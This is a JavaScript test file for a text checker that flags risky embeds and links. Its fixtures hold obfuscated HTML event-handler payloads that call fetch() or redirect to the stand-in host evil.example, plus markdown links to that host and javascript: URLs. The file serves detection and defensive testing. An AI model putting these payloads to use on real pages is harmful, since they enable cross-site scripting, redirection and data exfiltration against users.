import test from 'node:test';
import assert from 'node:assert/strict';
import { performance } from 'node:perf_hooks';
import { checkOut } from '../src/outside/text.js';

const codes = text => checkOut(text).found.map(item => item.what);

test('a tag that runs something and holds an address is held', () => {
  for (const answer of [
    '<details open ontoggle="fetch(\'//evil.example\')">x</details>', '<p onclick="location=\'//evil.example\'">x</p>', '<x onanimationstart=fetch(`//evil.example`)>',
    '<p title=">" onclick="location=\'//evil.example\'">x</p>', '<p\nONCLICK = "location=\'//evil.example\'">', '<p/onclick=location=\'//evil.example\'>', '<b x=y=" z=">" onclick="location=\'//evil.example\'">',
    '<p onclick="location=\'&sol;&sol;evil.example\'">', '<p onclick="location=\'\\x2f\\x2fevil.example\'">', '<p onclick="location=\'\\/\\/evil.example\'">', '<p onclick="location=\'/&Tab;/evil.example\'">', '<p data-u="//evil.example" onclick="location=this.dataset.u">',
  ]) assert.ok(codes(answer).includes('embed'), answer);
  for (const answer of ['<button onClick={save}>Save</button>', '<input onChange={event => setName(event.target.value)} />', '<b onclick="a()">x</b> // then this', '<p onclick="run()">\n// a comment\n</p>'])
    assert.deepEqual(codes(answer), [], answer);
});

test('code that only looks like a link or a picture goes out', () => {
  for (const answer of [
    "[Environment]::GetEnvironmentVariable('Path','User')", "[System.Windows.Forms.SendKeys]::Chord([uint16[]]@(0x12))", '.row > [data-x]:hover{color:red}', 'if (/^[a-z]:/.test(name)) return;', 'const re = /[\\]:/g;', '[features]:&str', "map[key]:'value'",
    "if (!['group', 'supergroup'].includes(chat.type)) return;", 'let v = vec![0; 4];', 'if (![1, 2].includes(n)) return;', 'x = a![b]!.c;',
    '<div className="row">\nconst data = await load();', '<b>Total</b> then set action = 1', 'for (i = 0; i<n; i++) { data = [] }',
  ]) assert.deepEqual(codes(answer), [], answer);
});

test('what can lead out behind "]:" is still held, however it is written', () => {
  for (const target of ['https:evil.example', 'HTTPS://evil.example', '//evil.example', '/\\evil.example', '\\/evil.example', '\\/\\/evil.example', 'https\\://evil.example', '<//evil.example>', '<\t//evil.example>', '</\t/evil.example>', '/&Tab;/evil.example', 'ht&Tab;tps:evil.example', 'ht&NewLine;tps:evil.example', '&#104;ttps&colon;x', '&sol;&sol;evil.example', 'vscode:open', 'javascript:alert(1)'])
    for (const answer of [`[docs]: ${target}`, `[x][a\\]b]\n\n[a\\]b]: ${target}`, `> [a]:\n> ${target}`]) assert.ok(codes(answer).includes('link'), answer);
});

test('a picture is still held', () => {
  for (const answer of ['![a](x.png)', '![](x.png)', '![a [b] c](x.png)', '![a\nb](x.png)', '![a][b]', '![a\\]b](x.png)']) assert.ok(codes(answer).includes('embed'), answer);
});

test('the new checks are quick on long rows', () => {
  for (const row of ['<a '.repeat(33000), '<a x="'.repeat(16000), `<a ${'x='.repeat(50000)}`, '![['.repeat(33000), '![a'.repeat(33000), `![${'[]'.repeat(50000)}`, ']:'.repeat(50000), `<a ${'onclick='.repeat(12000)}`, '<a<'.repeat(33000)]) {
    const from = performance.now();
    checkOut(row);
    assert.ok(performance.now() - from < 1000, `${row.slice(0, 12)} ${Math.round(performance.now() - from)} ms`);
  }
});
